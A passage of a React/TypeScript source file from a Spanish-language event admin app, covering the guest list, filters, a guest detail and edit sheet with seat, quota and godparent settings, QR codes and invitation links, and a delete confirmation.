              <p className="text-white/40 text-[10px] uppercase tracking-wider font-semibold mb-1.5">Ordenar por</p>
              <div className="flex gap-1.5">
                {([{ key: 'name', label: 'Nombre A-Z' }, { key: 'seat', label: 'Número de silla' }] as const).map(s => (
                  <button key={s.key} onClick={() => { setSortBy(s.key); setSortAsc(true); }}
                    className={`px-3 py-2 rounded-lg text-xs font-semibold border transition-all min-h-[36px] active:scale-95
                      ${sortBy === s.key ? 'bg-indigo-500/20 text-indigo-300 border-indigo-500/30' : 'bg-white/5 text-white/40 border-white/10 hover:bg-white/10'}`}>
                    {s.label}
                  </button>
                ))}
                <button onClick={() => setSortAsc(a => !a)}
                  className="px-3 py-2 rounded-lg text-xs font-semibold border bg-white/5 text-white/40 border-white/10 hover:bg-white/10 flex items-center gap-1 transition-all min-h-[36px] active:scale-95">
                  {sortAsc ? <SortAsc size={12} /> : <SortDesc size={12} />}
                  {sortAsc ? 'Ascendente' : 'Descendente'}
                </button>
              </div>
            </div>

            {activeFiltersCount > 0 && (
              <button onClick={() => { setStatusFilter('all'); setGroupFilter(''); }}
                className="text-xs text-red-400/80 hover:text-red-400 transition-colors flex items-center gap-1">
                <X size={11} /> Limpiar filtros
              </button>
            )}
          </div>
        )}
      </div>

      {/* Results count */}
      <div className="flex items-center justify-between px-0.5">
        <p className="text-white/30 text-xs">
          {personas(filtered)} personas · {filtered.length} invitaciones
          {search && <span> · "<span className="text-white/50">{search}</span>"</span>}
        </p>
        {viewMode === 'groups' && (
          <button
            onClick={() => {
              if (collapsedGroups.size > 0) setCollapsedGroups(new Set());
              else setCollapsedGroups(new Set(groupedGuests.map(([g]) => g)));
            }}
            className="text-xs text-white/30 hover:text-white/50 transition-colors">
            {collapsedGroups.size > 0 ? 'Expandir todos' : 'Colapsar todos'}
          </button>
        )}
      </div>

      {/* Guest list */}
      {viewMode === 'list' ? (
        <div className="space-y-2">
          {filtered.map(g => (
            <GuestRow key={g.id} g={g} onSelect={setSelectedGuest} onSeatChange={handleSeatChange} />
          ))}
          {filtered.length === 0 && <EmptyState search={search} statusFilter={statusFilter} />}
        </div>
      ) : (
        <div className="space-y-3">
          {groupedGuests.map(([groupName, groupGuests]) => {
            const isCollapsed = collapsedGroups.has(groupName);
            const confirmedCount = groupGuests.filter(g => g.status === 'confirmed' || g.status === 'attended').length;
            return (
              <div key={groupName} className="glass-dark rounded-2xl overflow-hidden">
                <button
                  onClick={() => toggleGroup(groupName)}
                  className="w-full flex items-center gap-3 px-4 py-3 hover:bg-white/5 transition-colors">
                  {isCollapsed ? <ChevronRight size={15} className="text-white/40 flex-none" /> : <ChevronDown size={15} className="text-white/40 flex-none" />}
                  <div className="flex-1 text-left min-w-0">
                    <p className="text-white font-semibold text-sm truncate">{groupName}</p>
                    <p className="text-white/40 text-[11px]">
                      {groupGuests.length} invitado{groupGuests.length !== 1 ? 's' : ''} · {confirmedCount} confirmado{confirmedCount !== 1 ? 's' : ''}
                    </p>
                  </div>
                  <div className="flex gap-1 flex-none">
                    {(['confirmed', 'invited', 'attended', 'declined'] as const).map(s => {
                      const c = groupGuests.filter(g => g.status === s).length;
                      if (!c) return null;
                      return (
                        <span key={s} className={`px-1.5 py-0.5 rounded-md text-[10px] font-semibold border ${statusMeta[s].bg}`}>
                          {c}
                        </span>
                      );
                    })}
                  </div>
                </button>
                {!isCollapsed && (
                  <div className="border-t border-white/5 divide-y divide-white/5">
                    {groupGuests.map(g => (
                      <GuestRow key={g.id} g={g} onSelect={setSelectedGuest} onSeatChange={handleSeatChange} compact />
                    ))}
                  </div>
                )}
              </div>
            );
          })}
          {groupedGuests.length === 0 && <EmptyState search={search} statusFilter={statusFilter} />}
        </div>
      )}

      {/* Guest detail sheet */}
      {selectedGuest && createPortal(
        <div
          className={`fixed inset-0 z-50 flex flex-col ${editMode ? '' : 'justify-end'}`}
          onClick={() => { if (!editMode) { setSelectedGuest(null); setEditMode(false); } }}
        >
          <div className="absolute inset-0 bg-black/60" />
          <div
            className={`relative bg-white flex flex-col animate-slide-up ${editMode ? 'flex-1' : 'rounded-t-3xl'}`}
            style={editMode ? {} : { maxHeight: '92vh' }}
            onClick={e => e.stopPropagation()}
          >
            {/* Drag handle — solo en modo detalle */}
            {!editMode && (
              <div className="flex justify-center pt-3 pb-1 flex-none">
                <div className="w-10 h-1 rounded-full bg-gray-200" />
              </div>
            )}

            {editMode ? (
              <>
                {/* Fixed header */}
                <div className="flex items-center justify-between px-5 py-3 border-b border-gray-100 flex-none"
                  style={{ paddingTop: 'max(12px, env(safe-area-inset-top, 12px))' }}>
                  <button
                    onClick={() => setEditMode(false)}
                    className="w-9 h-9 rounded-full bg-gray-100 flex items-center justify-center active:bg-gray-200 transition-all"
                  >
                    <X size={18} className="text-text-secondary" />
                  </button>
                  <p className="text-text-primary font-bold text-base">Editar invitado</p>
                  <div className="w-9" />
                </div>

                {/* Scrollable content */}
                <div className="flex-1 overflow-y-auto px-5 py-4 space-y-3">
                  <input type="text" placeholder="Nombre *" value={editName} required
                    onChange={e => setEditName(e.target.value)}
                    className="w-full px-3 py-3 rounded-xl bg-gray-50 border border-gray-200 text-text-primary text-sm focus:outline-none focus:border-accent/40 min-h-[48px]" />
                  <div className="grid grid-cols-2 gap-2">
                    <input type="tel" placeholder="Teléfono" value={editPhone}
                      onChange={e => setEditPhone(e.target.value)}
                      className="px-3 py-3 rounded-xl bg-gray-50 border border-gray-200 text-text-primary text-sm focus:outline-none focus:border-accent/40 min-h-[48px]" />
                    <input type="text" placeholder="Grupo" value={editGroup}
                      onChange={e => setEditGroup(e.target.value)}
                      list="edit-group-suggestions"
                      className="px-3 py-3 rounded-xl bg-gray-50 border border-gray-200 text-text-primary text-sm focus:outline-none focus:border-accent/40 min-h-[48px]" />
                    <datalist id="edit-group-suggestions">
                      {allGroups.map(g => <option key={g} value={g} />)}
                    </datalist>
                    <div className="col-span-2 flex items-center gap-2 px-3 py-3 rounded-xl bg-gray-50 border border-gray-200 min-h-[48px]">
                      <Armchair size={15} className="text-text-muted flex-none" />
                      <input
                        type="text"
                        placeholder="# Silla (ej: AL01, B5)"
                        value={editSeat}
                        onChange={e => setEditSeat(e.target.value)}
                        maxLength={10}
                        className="flex-1 bg-transparent text-text-primary text-sm focus:outline-none placeholder-text-muted/50"
                      />
                    </div>
                  </div>
                  <div className="flex items-center gap-2 px-3 py-3 rounded-xl bg-gray-50 border border-gray-200 min-h-[48px]">
                    <span className="text-text-muted text-sm flex-1">Acompañantes</span>
                    <button type="button" onClick={() => setEditPlusOnes(Math.max(0, editPlusOnes - 1))}
                      className="w-10 h-10 rounded-xl bg-gray-200 text-text-primary text-lg flex items-center justify-center active:bg-gray-300 active:scale-95">−</button>
                    <span className="text-text-primary text-base w-7 text-center font-bold">{editPlusOnes}</span>
                    <button type="button" onClick={() => setEditPlusOnes(editPlusOnes + 1)}
                      className="w-10 h-10 rounded-xl bg-gray-200 text-text-primary text-lg flex items-center justify-center active:bg-gray-300 active:scale-95">+</button>
                  </div>
                  <div className="space-y-2">
                    {[
                      { Icon: Utensils,   label: 'Comida', val: editFoodQ,  set: setEditFoodQ },
                      { Icon: GlassWater, label: 'Bebida', val: editDrinkQ, set: setEditDrinkQ },
                      { Icon: Cake,       label: 'Pastel', val: editCakeQ,  set: setEditCakeQ },
                    ].map(q => (
                      <div key={q.label} className="flex items-center gap-3 px-3 py-3 rounded-xl bg-gray-50 border border-gray-200 min-h-[48px]">
                        <q.Icon size={15} className="text-text-muted flex-none" />
                        <span className="text-text-secondary text-sm flex-1">{q.label}</span>
                        <div className="flex items-center gap-2">
                          <button type="button" onClick={() => q.set(Math.max(0, q.val - 1))}
                            className="w-10 h-10 rounded-xl bg-gray-200 text-text-primary text-lg flex items-center justify-center active:bg-gray-300 active:scale-95">−</button>
                          <span className="text-text-primary text-sm w-7 text-center font-bold">{q.val}</span>
                          <button type="button" onClick={() => q.set(q.val + 1)}
                            className="w-10 h-10 rounded-xl bg-gray-200 text-text-primary text-lg flex items-center justify-center active:bg-gray-300 active:scale-95">+</button>
                        </div>
                      </div>
                    ))}
                  </div>
                  {/* Godparent toggle */}
                  <button
                    type="button"
                    onClick={() => setEditIsGodparent(v => !v)}
                    className={`w-full flex items-center gap-3 px-4 py-3 rounded-xl border transition-all min-h-[48px]
                      ${editIsGodparent ? 'bg-amber-50 border-amber-300 text-amber-800' : 'bg-gray-50 border-gray-200 text-text-muted hover:bg-gray-100'}`}
                  >
                    <svg width="16" height="16" viewBox="0 0 24 24" fill={editIsGodparent ? '#d97706' : '#aaa'} stroke="none"><path d="M12 2l3.09 6.26L22 9.27l-5 4.87 1.18 6.88L12 17.77l-6.18 3.25L7 14.14 2 9.27l6.91-1.01L12 2z"/></svg>
                    <span className="text-sm font-medium flex-1 text-left">
                      {editIsGodparent ? 'Invitación de Honor (padrino/madrina)' : 'Marcar como padrino/madrina'}
                    </span>
                    <div className={`w-10 h-5 rounded-full transition-all relative flex-none ${editIsGodparent ? 'bg-amber-400' : 'bg-gray-200'}`}>
                      <div className={`absolute top-0.5 w-4 h-4 rounded-full bg-white shadow-sm transition-all ${editIsGodparent ? 'left-5' : 'left-0.5'}`} />
                    </div>
                  </button>
                  {editIsGodparent && (
                    <div className="space-y-2">
                      {godparentPhotoPreview && (
                        <div className="relative w-24 h-24 mx-auto">
                          <img src={godparentPhotoPreview} alt="Foto padrino"
                            className="w-24 h-24 rounded-full object-cover border-2 border-amber-300 shadow" />
                          <button type="button"
                            onClick={() => { setGodparentPhotoPreview(''); setEditGodparentPhoto(''); }}
                            className="absolute -top-1 -right-1 w-6 h-6 rounded-full bg-red-500 text-white text-xs flex items-center justify-center shadow">
                            <X size={12} />
                          </button>
                        </div>
                      )}
                      <input ref={godparentPhotoRef} type="file" accept="image/*" className="hidden"
                        onChange={e => {
                          const file = e.target.files?.[0];
                          if (!file) return;
                          const reader = new FileReader();
                          reader.onload = ev => {
                            const dataUrl = ev.target?.result as string;
                            setGodparentPhotoPreview(dataUrl);
                            setEditGodparentPhoto(dataUrl);
                          };
                          reader.readAsDataURL(file);
                        }}
                      />
                      <button type="button"
                        onClick={() => godparentPhotoRef.current?.click()}
                        className="w-full min-h-[48px] flex items-center justify-center gap-2 px-3 py-3 rounded-xl bg-amber-50 border border-dashed border-amber-300 text-amber-700 text-sm font-medium hover:bg-amber-100 transition-all">
                        <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round"><path d="M21 15v4a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2v-4"/><polyline points="17 8 12 3 7 8"/><line x1="12" y1="3" x2="12" y2="15"/></svg>
                        {godparentPhotoPreview ? 'Cambiar foto' : 'Subir foto del padrino/madrina'}
                      </button>
                    </div>
                  )}
                </div>

                {/* Fixed footer */}
                <div className="flex-none px-5 pt-3 border-t border-gray-100 flex gap-3"
                  style={{ paddingBottom: 'max(24px, env(safe-area-inset-bottom, 16px))' }}>
                  <button
                    onClick={() => setEditMode(false)}
                    className="flex-1 py-3.5 rounded-2xl bg-gray-100 text-text-secondary font-semibold text-sm active:scale-95 transition-all">
                    Cancelar
                  </button>
                  <button onClick={handleEditSave} disabled={!editName.trim() || editLoading}
                    className="flex-1 py-3.5 rounded-2xl bg-accent text-white font-semibold text-sm disabled:opacity-50 active:scale-95 transition-all">
                    {editLoading ? 'Guardando...' : 'Guardar'}
                  </button>
                </div>
              </>
            ) : (
              <>
                {/* Header fijo del detalle */}
                <div className="flex-none flex items-center justify-between gap-3 px-5 py-3.5 border-b border-gray-100 min-h-[56px]">
                  <div className="min-w-0">
                    <h2 className="text-lg font-bold text-text-primary truncate">{selectedGuest.name}</h2>
                    {selectedGuest.group_name && (
                      <p className="text-text-secondary text-xs mt-0.5">{selectedGuest.group_name}</p>
                    )}
                  </div>
                  <div className="flex items-center gap-2 flex-none">
                    <button onClick={() => startEdit(selectedGuest)}
                      className="flex items-center gap-1.5 px-3.5 rounded-xl bg-gray-100 text-text-secondary text-xs font-medium hover:bg-gray-200 active:scale-95 transition-all min-h-[44px]">
                      <Pencil size={13} /> Editar
                    </button>
                    <button onClick={() => setSelectedGuest(null)}
                      className="w-11 h-11 rounded-full bg-gray-100 flex items-center justify-center active:bg-gray-200 transition-all flex-none">
                      <X size={18} className="text-text-secondary" />
                    </button>
                  </div>
                </div>
                <div className="flex-1 overflow-y-auto px-5" style={{ paddingBottom: 'calc(24px + env(safe-area-inset-bottom, 0px))' }}>
                <div className="pt-4">

                  {selectedGuest.is_godparent && (
                    <div className="flex items-center gap-2 mb-4 px-4 py-3 rounded-xl border"
                      style={{ background: 'linear-gradient(135deg, #fef9c3, #fde68a)', borderColor: '#f59e0b' }}>
                      <svg width="14" height="14" viewBox="0 0 24 24" fill="#d97706" stroke="none"><path d="M12 2l3.09 6.26L22 9.27l-5 4.87 1.18 6.88L12 17.77l-6.18 3.25L7 14.14 2 9.27l6.91-1.01L12 2z"/></svg>
                      <span className="text-sm font-semibold" style={{ color: '#92400e' }}>Invitación de Honor — Padrino / Madrina</span>
                    </div>
                  )}
                  <div className="mb-4">
                    <p className="text-[10px] text-text-muted uppercase tracking-wider font-semibold mb-2">Estado</p>
                    <div className="flex gap-2 flex-wrap">
                      {(['invited', 'confirmed', 'declined', 'attended'] as const).map(s => (
                        <button key={s} onClick={() => handleStatusChange(s)}
                          className={`px-3 py-2.5 rounded-xl text-xs font-semibold border transition-all min-h-[40px] active:scale-95
                            ${selectedGuest.status === s
                              ? s === 'confirmed' ? 'bg-green-100 text-green-700 border-green-300'
                              : s === 'attended'  ? 'bg-purple-100 text-purple-700 border-purple-300'
                              : s === 'declined'  ? 'bg-red-100 text-red-700 border-red-300'
                              : 'bg-blue-100 text-blue-700 border-blue-300'
                              : 'bg-gray-50 text-text-muted border-gray-200 hover:bg-gray-100'}`}>
                          {statusMeta[s].label}
                        </button>
                      ))}
                    </div>
                  </div>

                  {/* Quick actions — always visible at top */}
                  <div className="flex gap-2 mb-4">
                    <button onClick={() => showQr(selectedGuest)}
                      className="flex-1 py-2.5 rounded-xl bg-gray-100 text-text-primary text-sm font-medium
                                 hover:bg-gray-200 active:scale-95 transition-all flex items-center justify-center gap-1.5">
                      <QrCode size={15} /> Ver QR
                    </button>
                    <button
                      onClick={async () => { await copyToClipboard(getInvitationUrl(selectedGuest.token)); notify('✅ Link copiado'); }}
                      className="flex-1 py-2.5 rounded-xl bg-gray-100 text-text-primary text-sm font-medium
                                 hover:bg-gray-200 active:scale-95 transition-all flex items-center justify-center gap-1.5">
                      <Link2 size={15} /> Copiar link
                    </button>
                    <button
                      onClick={() => handleDuplicate(selectedGuest)}
                      disabled={duplicateLoading}
                      title="Duplicar"
                      className="px-3.5 py-2.5 rounded-xl bg-indigo-50 text-indigo-500 text-sm font-medium hover:bg-indigo-100 active:scale-95 transition-all flex items-center justify-center disabled:opacity-50">
                      <Copy size={15} />
                    </button>
                    <button onClick={() => setDeleteConfirm(selectedGuest.id)}
                      className="px-3.5 py-2.5 rounded-xl bg-red-50 text-red-500 text-sm font-medium hover:bg-red-100 active:scale-95 transition-all flex items-center justify-center">
                      <Trash2 size={15} />
                    </button>
                  </div>

                  <div className="grid grid-cols-2 gap-2 mb-4">
                    {selectedGuest.phone && (
                      <div className="bg-gray-50 rounded-xl p-3">
                        <p className="text-[10px] text-text-muted uppercase tracking-wider">Teléfono</p>
                        <p className="text-text-primary text-sm font-medium mt-0.5">{selectedGuest.phone}</p>
                      </div>
                    )}
                    {selectedGuest.plus_ones > 0 && (
                      <div className="bg-gray-50 rounded-xl p-3">
                        <p className="text-[10px] text-text-muted uppercase tracking-wider">Acompañantes</p>
                        <p className="text-text-primary text-sm font-medium mt-0.5">+{selectedGuest.plus_ones} ({selectedGuest.plus_ones + 1} en total)</p>
                      </div>
                    )}
                    <div className="bg-gray-50 rounded-xl p-3">
                      <p className="text-[10px] text-text-muted uppercase tracking-wider">Cuotas</p>
                      <p className="text-text-primary text-xs mt-0.5 flex items-center gap-1.5">
                        <Utensils size={11} />{selectedGuest.food_quota} · <GlassWater size={11} />{selectedGuest.drink_quota} · <Cake size={11} />{selectedGuest.cake_quota}
                      </p>
                    </div>
                    {selectedGuest.seat_number && (
                      <div className="bg-gray-50 rounded-xl p-3">
                        <p className="text-[10px] text-text-muted uppercase tracking-wider">Silla</p>
                        <p className="text-text-primary text-sm font-medium mt-0.5 flex items-center gap-1">
                          <Armchair size={13} /> {selectedGuest.seat_number}
                        </p>
                      </div>
                    )}
                  </div>

                  {/* Notas */}
                  <div className="mb-4">
                    <p className="text-[10px] text-text-muted uppercase tracking-wider font-semibold mb-2">Notas internas</p>
                    <div className="relative">
                      <textarea
                        value={editNotes}
                        onChange={e => setEditNotes(e.target.value)}
                        placeholder="Ej: alérgica al gluten, mesa preferida, viene tarde..."
                        rows={2}
                        className="w-full px-3 py-2.5 rounded-xl bg-gray-50 border border-gray-200 text-text-primary
                                   text-sm placeholder-text-muted/60 focus:outline-none focus:border-accent/40 resize-none"
                      />
                      {editNotes !== (selectedGuest.notes || '') && (
                        <button
                          onClick={() => handleSaveNotes(selectedGuest.id, editNotes)}
                          disabled={savingNotes}
                          className="mt-1.5 px-3 py-1.5 rounded-lg bg-accent text-white text-xs font-semibold
                                     disabled:opacity-50 transition-all hover:bg-accent/90">
                          {savingNotes ? 'Guardando...' : 'Guardar nota'}
                        </button>
                      )}
                    </div>
                  </div>

                  <div className="bg-gray-50 rounded-2xl p-4 mb-4">
                    <p className="text-[10px] text-text-muted uppercase tracking-wider font-semibold mb-3">Historial</p>
                    <div className="space-y-2.5">
                      {[
                        { Icon: Mail,         label: 'Invitado',      ts: selectedGuest.created_at, always: true },
                        {
                          Icon: selectedGuest.rsvp_confirmed ? CheckCircle2 : XCircle,
                          label: selectedGuest.rsvp_confirmed ? 'Confirmó RSVP' : (selectedGuest.rsvp_confirmed_at ? 'Declinó RSVP' : 'RSVP pendiente'),
                          ts: selectedGuest.rsvp_confirmed_at, always: false,
                        },
                        { Icon: PartyPopper, label: 'Check-in', ts: selectedGuest.checked_in_at, always: false },
                      ].map(row => (
                        <div key={row.label} className="flex items-center gap-2.5">
                          <row.Icon size={16} className={!row.always && !row.ts ? 'opacity-25 text-text-muted' : 'text-text-secondary'} />
                          <div className="flex-1">
                            <p className={`text-sm ${row.ts || row.always ? 'text-text-primary font-medium' : 'text-text-muted'}`}>
                              {row.label}
                            </p>
                            {row.ts && <p className="text-[11px] text-text-muted">{formatTs(row.ts)}</p>}
                          </div>
                        </div>
                      ))}
                    </div>
                  </div>

                  <div className="bg-gray-50 rounded-2xl p-4 mb-5">
                    <p className="text-[10px] text-text-muted uppercase tracking-wider font-semibold mb-3">Entregas</p>
                    <div className="grid grid-cols-2 gap-2">
                      {([
                        { type: 'check_in', Icon: ClipboardList, label: 'Check-in', quota: 1 },
                        { type: 'food',     Icon: Utensils,      label: 'Comida',   quota: selectedGuest.food_quota },
                        { type: 'drink',    Icon: GlassWater,    label: 'Bebida',   quota: selectedGuest.drink_quota },
                        { type: 'cake',     Icon: Cake,          label: 'Pastel',   quota: selectedGuest.cake_quota },
                      ] as const).map(({ type, Icon, label, quota }) => {
                        const r = redemptionOf(selectedGuest, type);
                        return (
                          <div key={type} className={`flex items-center gap-2 p-2.5 rounded-xl border
                            ${r?.redeemed ? 'bg-green-50 border-green-200' : 'bg-white border-gray-100'}`}>
                            <Icon size={16} className={r?.redeemed ? 'text-green-600' : 'text-text-muted'} />
                            <div className="flex-1 min-w-0">
                              <p className="text-xs font-medium text-text-primary">{label}</p>
                              <p className="text-[10px] text-text-muted">Cuota: {quota}</p>
                              {r?.redeemed && r.redeemed_at && (
                                <p className="text-[10px] text-green-600">{formatTs(r.redeemed_at)}</p>
                              )}
                            </div>
                            {r?.redeemed && <Check size={14} className="text-green-500 flex-none" />}
                          </div>
                        );
                      })}
                    </div>
                  </div>

                  {/* WhatsApp individual */}
                  {selectedGuest.phone && (
                    <button
                      onClick={() => openWhatsApp(selectedGuest)}
                      className="w-full py-3 rounded-xl bg-green-50 text-green-700 text-sm font-medium
                                 hover:bg-green-100 active:scale-95 transition-all flex items-center justify-center gap-2 mb-2">
                      <MessageCircle size={16} /> Enviar por WhatsApp
                    </button>
                  )}
                </div>
                </div>
              </>
            )}
          </div>
        </div>,
        document.body
      )}

      {/* Delete confirm */}
      {deleteConfirm && createPortal(
        <div className="fixed inset-0 z-50 flex items-center justify-center p-4" onClick={() => setDeleteConfirm(null)}>
          <div className="absolute inset-0 bg-black/60" />
          <div className="relative bg-white rounded-3xl p-6 max-w-sm w-full text-center animate-slide-up" onClick={e => e.stopPropagation()}>
            <Trash2 size={36} className="mx-auto text-red-400 mb-3" />
            <h3 className="text-lg font-bold text-text-primary mb-2">¿Eliminar invitado?</h3>
            <p className="text-text-secondary text-sm mb-5">Esta acción no se puede deshacer.</p>
            <div className="flex gap-3">
              <button onClick={() => handleDelete(deleteConfirm)}
                className="flex-1 py-3 rounded-xl bg-red-500 text-white font-semibold hover:bg-red-600 transition-all">Eliminar</button>
              <button onClick={() => setDeleteConfirm(null)}
                className="flex-1 py-3 rounded-xl bg-gray-100 text-text-secondary hover:bg-gray-200 transition-all">Cancelar</button>
            </div>
          </div>
        </div>,
        document.body
      )}

      {/* QR Modal */}
      {qrPreview && createPortal(
        <div className="fixed inset-0 z-50 flex items-center justify-center p-4" onClick={() => setQrPreview(null)}>
          <div className="absolute inset-0 bg-black/60" />
          <div className="relative bg-white rounded-3xl p-6 max-w-sm w-full text-center animate-slide-up" onClick={e => e.stopPropagation()}>
            <h3 className="text-lg font-bold text-text-primary mb-1">{qrPreview.name}</h3>
            <p className="text-text-muted text-sm mb-4">Código QR de invitación</p>
            <img src={qrPreview.dataUrl} alt="QR" className="w-56 h-56 mx-auto rounded-2xl" />
            <div className="flex gap-2 mt-5">
              <button onClick={() => downloadQrImage(qrPreview.token, qrPreview.name)}
                className="flex-1 py-3 rounded-xl bg-admin-accent text-white font-semibold text-sm hover:bg-admin-accent/90 transition-all">
                Descargar PNG
              </button>
              <button onClick={() => setQrPreview(null)}
                className="px-4 py-3 rounded-xl bg-gray-100 text-text-secondary hover:bg-gray-200 transition-all text-sm">
                Cerrar
              </button>
            </div>
          </div>
        </div>,
        document.body
      )}
    </div>
  );
}

// ─── GuestRow ────────────────────────────────────────────────────────────────
function GuestRow({
  g, onSelect, onSeatChange, compact = false,
}: {
  g: GuestWithRedemptions;
  onSelect: (g: GuestWithRedemptions) => void;
  onSeatChange: (id: string, seat: string) => void;
  compact?: boolean;
}) {
  const sm = statusMeta[g.status] || statusMeta.invited;
  const redemptionIcons = [
    { type: 'check_in', Icon: ClipboardList },
    { type: 'food',     Icon: Utensils },
    { type: 'drink',    Icon: GlassWater },
    { type: 'cake',     Icon: Cake },
  ] as const;

  if (compact) {
    return (
      <div onClick={() => onSelect(g)}
        className="flex items-center gap-3 px-4 py-2.5 hover:bg-white/5 transition-colors cursor-pointer active:bg-white/10">
        <span className={`w-2 h-2 rounded-full flex-none ${sm.dot}`} />
        <div className="flex-1 min-w-0">
          <p className="text-white text-sm font-medium truncate">{g.name}</p>
          {g.plus_ones > 0 && (
            <span className="text-purple-400 text-[11px] flex items-center gap-0.5">
              <Users size={9} /> {g.plus_ones + 1} personas
            </span>
          )}
        </div>
        <div className="flex items-center gap-2 flex-none">
          <div onClick={e => e.stopPropagation()}>
            <SeatCell value={g.seat_number} onChange={val => onSeatChange(g.id, val)} />
          </div>
          <div className="flex gap-1">
            {redemptionIcons.map(({ type, Icon }) => {
              const r = g.redemptions?.find(r => r.type === type);
              return <Icon key={type} size={11} className={r?.redeemed ? 'text-green-400' : 'text-white/15'} />;
            })}
          </div>
        </div>
      </div>
    );
  }

  return (
    <div onClick={() => onSelect(g)}
      className="w-full text-left rounded-2xl overflow-hidden transition-all active:scale-[0.99] cursor-pointer"
      style={{ background: 'linear-gradient(135deg,#fff 0%,#fef9f0 100%)' }}>
      <div className="p-3.5">
        <div className="flex items-center gap-3">
          <span className={`w-2.5 h-2.5 rounded-full flex-none ${sm.dot}`} />
          <div className="flex-1 min-w-0">
            <p className="font-semibold text-text-primary text-sm truncate">{g.name}</p>
            <div className="flex items-center gap-2 mt-0.5 flex-wrap">
              <span className={`text-xs ${sm.color}`}>{sm.label}</span>
              {g.group_name && <span className="text-text-muted text-xs">· {g.group_name}</span>}
              {g.plus_ones > 0 && (
                <span className="text-purple-500 text-xs font-semibold flex items-center gap-0.5">
                  · <Users size={10} /> {g.plus_ones + 1}
                </span>
              )}
              {g.notes && (
                <span title={g.notes} className="text-amber-500/70">
                  <StickyNote size={10} />
                </span>
              )}
            </div>
          </div>
          <div className="flex items-center gap-2 flex-none">
            <div onClick={e => e.stopPropagation()}>
              <SeatCell value={g.seat_number} onChange={val => onSeatChange(g.id, val)} />
            </div>
            <div className="flex gap-1">
              {redemptionIcons.map(({ type, Icon }) => {
                const r = g.redemptions?.find(r => r.type === type);
                return <Icon key={type} size={12} className={r?.redeemed ? 'text-green-500' : 'text-gray-300'} />;
              })}
            </div>
          </div>
        </div>
      </div>
    </div>
  );
}

// ─── EmptyState ───────────────────────────────────────────────────────────────
function EmptyState({ search, statusFilter }: { search: string; statusFilter: StatusFilter }) {
  return (
    <div className="glass-dark rounded-2xl p-10 text-center">
      <Users size={32} className="mx-auto text-white/20 mb-2" />
      <p className="text-white/40 text-sm">
        {search || statusFilter !== 'all' ? 'Sin resultados para ese filtro' : 'Aún no hay invitados'}
      </p>
    </div>
  );
}

// ─── SeatCell ────────────────────────────────────────────────────────────────
function SeatCell({ value, onChange }: { value: string | null; onChange: (v: string) => void }) {
  const [editing, setEditing] = useState(false);
  const [draft, setDraft] = useState('');
  const inputRef = useRef<HTMLInputElement>(null);

  function startEdit() {
    setDraft(value ?? '');
    setEditing(true);
    setTimeout(() => inputRef.current?.select(), 0);
  }

  function commit() {
    setEditing(false);
    if (draft !== (value ?? '')) onChange(draft);
  }

  function handleKey(e: React.KeyboardEvent) {
    if (e.key === 'Enter') { e.preventDefault(); commit(); }
    if (e.key === 'Escape') { setEditing(false); }
  }

  if (editing) {
    return (
      <input
        ref={inputRef}
        value={draft}
        onChange={e => setDraft(e.target.value)}
        onBlur={commit}
        onKeyDown={handleKey}
        className="w-14 px-1.5 py-2 rounded-lg bg-indigo-50 border border-indigo-300 text-indigo-700
                   text-xs font-semibold text-center focus:outline-none focus:ring-2 focus:ring-indigo-400 min-h-[36px]"
        placeholder="#"
        maxLength={6}
      />
    );
  }

  return (
    <button
      onClick={startEdit}
      className={`flex items-center gap-0.5 px-2 py-2 rounded-lg text-xs font-semibold transition-all min-h-[36px] active:scale-95
        ${value
          ? 'bg-indigo-100 text-indigo-700 hover:bg-indigo-200'
          : 'bg-orange-50 text-orange-400 hover:bg-orange-100 border border-dashed border-orange-300'}`}
      title={value ? 'Editar silla' : 'Asignar silla'}
    >
      <Armchair size={11} />
      {value ?? '—'}
    </button>
  );
}
